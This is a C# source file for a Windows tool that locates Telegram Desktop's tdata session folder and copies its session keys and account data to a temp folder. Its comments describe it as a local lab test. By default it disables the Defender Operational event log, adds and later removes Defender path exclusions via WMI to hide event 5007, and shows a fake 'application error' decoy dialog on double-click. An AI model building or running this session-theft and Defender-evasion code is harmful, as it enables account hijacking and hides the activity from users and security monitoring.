using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Diagnostics.Eventing.Reader;
using System.IO;
using System.Management;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

// Lab test: copy the local Telegram Desktop (MSIX/UWP) session data to a local temp folder
// and verify the copy hash-by-hash. Local only - no network, no exfiltration.
//   /raw     -> no Defender evasion at all (plain copy)            -> status_raw.txt
//   default  -> same evasion chain as the keylogger lab (disable
//               Defender Operational channel while adding/removing
//               exclusions for the tool folder + output folder)  -> status.txt
// The copied folder is left in place for external verification and is deleted manually afterwards.
class TelegramSessionCopy
{
    private const string Chan = "Microsoft-Windows-Windows Defender/Operational";
    private const string MutexName = "Global\\TGSessionCopyMutex";
    private static readonly string DefaultOutRoot = Path.Combine(Path.GetTempPath(), "opencode");

    private static List<string> CandidateSources()
    {
        List<string> list = new List<string>();
        string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string roaming = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        // Microsoft Store / MSIX build
        list.Add(Path.Combine(local, "Packages", "TelegramMessengerLLP.TelegramDesktop_t4vj0pshhgkwm", "LocalCache", "Roaming", "Telegram Desktop UWP", "tdata"));
        // Classic installer downloaded from telegram.org
        list.Add(Path.Combine(roaming, "Telegram Desktop", "tdata"));
        // Portable build: tdata sits next to a running Telegram.exe
        try
        {
            foreach (Process p in Process.GetProcessesByName("Telegram"))
            {
                try
                {
                    string exe = p.MainModule.FileName;
                    if (string.IsNullOrEmpty(exe)) continue;
                    string dir = Path.GetDirectoryName(exe);
                    if (string.IsNullOrEmpty(dir)) continue;
                    string td = Path.Combine(dir, "tdata");
                    bool seen = false;
                    foreach (string x in list)
                        if (string.Equals(x, td, StringComparison.OrdinalIgnoreCase)) { seen = true; break; }
                    if (!seen) list.Add(td);
                }
                catch { }
            }
        }
        catch { }
        return list;
    }

    private static string ResolveSource(string explicitSrc)
    {
        if (!string.IsNullOrEmpty(explicitSrc)) return explicitSrc;
        List<string> candidates = CandidateSources();
        foreach (string c in candidates)
            if (Directory.Exists(c)) return c;
        return candidates.Count > 0 ? candidates[0] : "";
    }

    private static string _dir, _exePath, _statusPath, _src, _outRoot, _outDir, _mode = "evade", _state = "init", _error = "", _items = "";
    private static readonly List<string> _trace = new List<string>();
    private static bool _admin, _evade;
    private static int _files = 0, _matched = 0, _mismatched = 0;
    private static long _bytes = 0, _durationMs = 0;
    private static int _exclCountBefore = -1, _exclCountAfter = -1, _evt5007Before = -1, _evt5007After = -1;
    private static bool _exclListed, _exclListedOut, _exclListedAfter, _exclListedOutAfter;
    private static string _chanBefore = "", _chanAfterAdd = "", _chanNow = "", _wmiAddDir = "", _wmiAddOut = "", _wmiRemoveDir = "", _wmiRemoveOut = "";

    private static void Trace(string msg)
    {
        _trace.Add(DateTime.Now.ToString("HH:mm:ss") + " " + msg);
    }

    private static string RunHidden(string file, string args, out int exitCode)
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(file, args);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            Process p = Process.Start(psi);
            string o = p.StandardOutput.ReadToEnd();
            o += p.StandardError.ReadToEnd();
            if (!p.WaitForExit(15000))
            {
                try { p.Kill(); } catch { }
                exitCode = -1;
                return o;
            }
            exitCode = p.ExitCode;
            return o;
        }
        catch (Exception ex)
        {
            exitCode = -2;
            return ex.Message;
        }
    }

    private static string ChannelEnabled()
    {
        int rc;
        string o = RunHidden("wevtutil.exe", "gl \"" + Chan + "\"", out rc);
        foreach (string line in o.Split('\n'))
        {
            string t = line.Trim();
            if (t.StartsWith("enabled:")) return t;
        }
        return "unknown";
    }

    private static bool SetChannel(bool enable, out int exitCode)
    {
        RunHidden("wevtutil.exe", "sl \"" + Chan + "\" /e:" + (enable ? "true" : "false"), out exitCode);
        return exitCode == 0;
    }

    private static string WmiAddRemove(string method, string dir)
    {
        try
        {
            ManagementClass mc = new ManagementClass("root\\Microsoft\\Windows\\Defender", "MSFT_MpPreference", null);
            ManagementBaseObject inParams = mc.GetMethodParameters(method);
            inParams["ExclusionPath"] = new string[] { dir };
            mc.InvokeMethod(method, inParams, null);
            return "ok";
        }
        catch (Exception ex)
        {
            return "ERR " + ex.Message;
        }
    }

    private static bool CheckExclusionListed(string dir)
    {
        try
        {
            using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths", false))
            {
                if (k == null) return false;
                foreach (string n in k.GetValueNames())
                {
                    if (string.Equals(n, dir, StringComparison.OrdinalIgnoreCase)) return true;
                }
            }
        }
        catch { }
        return false;
    }

    private static int CountPathExclusions()
    {
        try
        {
            using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths", false))
            {
                if (k == null) return -1;
                return k.GetValueNames().Length;
            }
        }
        catch { return -1; }
    }

    private static int Count5007()
    {
        try
        {
            EventLogQuery q = new EventLogQuery(Chan, PathType.LogName, "*[System[(EventID=5007)]]");
            int n = 0;
            using (EventLogReader r = new EventLogReader(q))
            {
                while (r.ReadEvent() != null) n++;
            }
            return n;
        }
        catch { return -1; }
    }

    private static string Sha256Hex(string path)
    {
        using (SHA256 sha = SHA256.Create())
        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
        {
            byte[] h = sha.ComputeHash(fs);
            StringBuilder sb = new StringBuilder();
            foreach (byte b in h) sb.Append(b.ToString("x2"));
            return sb.ToString();
        }
    }

    private static void CopyFile(string sp, string dp)
    {
        string parent = Path.GetDirectoryName(dp);
        if (!Directory.Exists(parent)) Directory.CreateDirectory(parent);
        File.Copy(sp, dp, true);
        _files++;
        _bytes += new FileInfo(sp).Length;
        string h1 = Sha256Hex(sp);
        string h2 = Sha256Hex(dp);
        if (h1 == h2) _matched++;
        else
        {
            _mismatched++;
            Trace("hash mismatch: " + sp);
        }
    }

    private static void CopyDir(string sp, string dp)
    {
        if (!Directory.Exists(dp)) Directory.CreateDirectory(dp);
        foreach (string f in Directory.GetFiles(sp))
            CopyFile(f, Path.Combine(dp, Path.GetFileName(f)));
        foreach (string d in Directory.GetDirectories(sp))
            CopyDir(d, Path.Combine(dp, Path.GetFileName(d)));
    }

    private static void CopySession()
    {
        Stopwatch sw = Stopwatch.StartNew();
        try
        {
            if (!Directory.Exists(_src))
            {
                _state = "src_missing";
                Trace("source tdata missing: " + _src);
                return;
            }
            if (Directory.Exists(_outDir)) Directory.Delete(_outDir, true);
            Directory.CreateDirectory(_outDir);

            List<string> items = new List<string>();
            if (File.Exists(Path.Combine(_src, "key_datas"))) items.Add("key_datas");
            if (File.Exists(Path.Combine(_src, "settingss"))) items.Add("settingss");
            foreach (string entry in Directory.GetFileSystemEntries(_src))
            {
                string name = Path.GetFileName(entry);
                if (Regex.IsMatch(name, "^[0-9A-Fa-f]{16}")) items.Add(name);
            }
            items.Sort(StringComparer.OrdinalIgnoreCase);
            _items = string.Join(",", items.ToArray());
            Trace("session items: " + _items);

            foreach (string name in items)
            {
                string sp = Path.Combine(_src, name);
                string dp = Path.Combine(_outDir, name);
                if (Directory.Exists(sp)) CopyDir(sp, dp);
                else if (File.Exists(sp)) CopyFile(sp, dp);
            }
            _state = _mismatched == 0 ? "copied" : "copied_with_mismatch";
            Trace("copy done files=" + _files + " matched=" + _matched + " mismatch=" + _mismatched + " bytes=" + _bytes);
        }
        catch (Exception ex)
        {
            _state = "copy_error";
            _error = ex.GetType().Name + ": " + ex.Message;
            Trace("copy error: " + ex.Message);
        }
        finally
        {
            sw.Stop();
            _durationMs = sw.ElapsedMilliseconds;
        }
    }

    private static void WriteStatus()
    {
        StringBuilder sb = new StringBuilder();
        sb.AppendLine("--- TelegramSessionCopy status ---");
        sb.AppendLine("state: " + _state);
        sb.AppendLine("mode: " + _mode);
        sb.AppendLine("time: " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"));
        sb.AppendLine("exe: " + _exePath);
        sb.AppendLine("pid: " + Process.GetCurrentProcess().Id);
        sb.AppendLine("admin: " + _admin);
        sb.AppendLine("src: " + _src);
        sb.AppendLine("out: " + _outDir);
        sb.AppendLine("session_items: " + _items);
        sb.AppendLine("files_copied: " + _files);
        sb.AppendLine("files_hash_matched: " + _matched);
        sb.AppendLine("files_hash_mismatched: " + _mismatched);
        sb.AppendLine("bytes_copied: " + _bytes);
        sb.AppendLine("duration_ms: " + _durationMs);
        sb.AppendLine("channel_before: [" + _chanBefore + "] after_add: [" + _chanAfterAdd + "] now: [" + _chanNow + "]");
        sb.AppendLine("wmi_add_dir: " + _wmiAddDir);
        sb.AppendLine("wmi_add_out: " + _wmiAddOut);
        sb.AppendLine("exclusion_listed_dir: " + _exclListed);
        sb.AppendLine("exclusion_listed_out: " + _exclListedOut);
        sb.AppendLine("wmi_remove_dir: " + _wmiRemoveDir);
        sb.AppendLine("wmi_remove_out: " + _wmiRemoveOut);
        sb.AppendLine("exclusions_registry_count: before=" + _exclCountBefore + " after=" + _exclCountAfter);
        sb.AppendLine("excluded_listed_after: dir=" + _exclListedAfter + " out=" + _exclListedOutAfter);
        sb.AppendLine("event5007_total: before=" + _evt5007Before + " after=" + _evt5007After);
        sb.AppendLine("error: " + _error);
        sb.AppendLine("trace:");
        foreach (string t in _trace) sb.AppendLine("  " + t);
        try { File.WriteAllText(_statusPath, sb.ToString(), new UTF8Encoding(false)); } catch { }
    }

    [STAThread]
    private static void Main(string[] args)
    {
        _dir = AppDomain.CurrentDomain.BaseDirectory.TrimEnd(Path.DirectorySeparatorChar);
        _exePath = Process.GetCurrentProcess().MainModule.FileName;
        bool raw = false;
        string explicitSrc = null;
        foreach (string a in args)
        {
            string t = a.Trim();
            if (t.Length == 0) continue;
            string tl = t.ToLowerInvariant();
            if (tl == "/raw" || tl == "-raw" || tl == "raw") raw = true;
            else if (t[0] != '/' && t[0] != '-')
            {
                try
                {
                    if (File.Exists(t)) t = Path.GetDirectoryName(Path.GetFullPath(t));
                    if (!Directory.Exists(t)) continue;
                    string trimmed = t.TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);
                    if (string.Equals(Path.GetFileName(trimmed), "tdata", StringComparison.OrdinalIgnoreCase)
                        || File.Exists(Path.Combine(t, "key_datas")))
                        explicitSrc = t;
                    else if (Directory.Exists(Path.Combine(t, "tdata")))
                        explicitSrc = Path.Combine(t, "tdata");
                }
                catch { }
            }
        }
        _evade = !raw;
        _mode = _evade ? "evade" : "raw";
        _src = ResolveSource(explicitSrc);
        _outRoot = DefaultOutRoot;
        _outDir = Path.Combine(_outRoot, _evade ? "tg_session_copy" : "tg_session_copy_raw");
        _statusPath = Path.Combine(_dir, _evade ? "status.txt" : "status_raw.txt");
        try { _admin = new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator); } catch { }

        if (args.Length == 0)
        {
            // Decoy: on a plain double-click show a broken-binary error, then continue normally.
            MessageBox.Show("The application was unable to start correctly (0xc000007b). Click OK to close the application.",
                Path.GetFileName(_exePath) + " - Application Error", MessageBoxButtons.OK, MessageBoxIcon.Error);
        }

        bool createdNew;
        Mutex mutex = new Mutex(true, MutexName, out createdNew);
        if (!createdNew) return;
        try
        {
            Trace("start mode=" + _mode + " exe=" + _exePath + " admin=" + _admin);
            Trace("source=" + _src + " explicit=" + (explicitSrc != null) + " candidates=" + string.Join("|", CandidateSources().ToArray()));
            if (!_admin)
            {
                _state = "not_admin";
                WriteStatus();
                return;
            }

            _chanBefore = ChannelEnabled();
            _exclCountBefore = CountPathExclusions();
            _evt5007Before = Count5007();
            Trace("baseline channel=" + _chanBefore + " exclusions=" + _exclCountBefore + " 5007=" + _evt5007Before);

            if (_evade)
            {
                Directory.CreateDirectory(_outDir);
                int rc;
                SetChannel(false, out rc);
                Trace("channel disable rc=" + rc + " state=" + ChannelEnabled());
                _wmiAddDir = WmiAddRemove("Add", _dir);
                _wmiAddOut = WmiAddRemove("Add", _outDir);
                Trace("wmi Add dir=" + _wmiAddDir + " out=" + _wmiAddOut);
                Thread.Sleep(2000);
                SetChannel(true, out rc);
                _chanAfterAdd = ChannelEnabled();
                Trace("channel enable rc=" + rc + " state=" + _chanAfterAdd);
                _exclListed = CheckExclusionListed(_dir);
                _exclListedOut = CheckExclusionListed(_outDir);
                Trace("exclusion listed dir=" + _exclListed + " out=" + _exclListedOut);
            }

            CopySession();

            if (_evade)
            {
                int rc;
                SetChannel(false, out rc);
                Trace("cleanup: channel disable rc=" + rc);
                _wmiRemoveDir = WmiAddRemove("Remove", _dir);
                _wmiRemoveOut = WmiAddRemove("Remove", _outDir);
                Trace("cleanup: wmi Remove dir=" + _wmiRemoveDir + " out=" + _wmiRemoveOut);
                Thread.Sleep(4000);
                SetChannel(true, out rc);
                Trace("cleanup: channel enable rc=" + rc + " state=" + ChannelEnabled());
            }

            _exclCountAfter = CountPathExclusions();
            _exclListedAfter = CheckExclusionListed(_dir);
            _exclListedOutAfter = CheckExclusionListed(_outDir);
            _evt5007After = Count5007();
            _chanNow = ChannelEnabled();
            Trace("after: exclusions=" + _exclCountAfter + " listed dir=" + _exclListedAfter + " out=" + _exclListedOutAfter +
                  " 5007=" + _evt5007After + " channel=" + _chanNow);
        }
        catch (Exception ex)
        {
            _state = "error";
            _error = ex.GetType().Name + ": " + ex.Message;
            Trace("fatal: " + ex.Message);
        }
        finally
        {
            WriteStatus();
            try { mutex.ReleaseMutex(); } catch { }
        }
    }
}
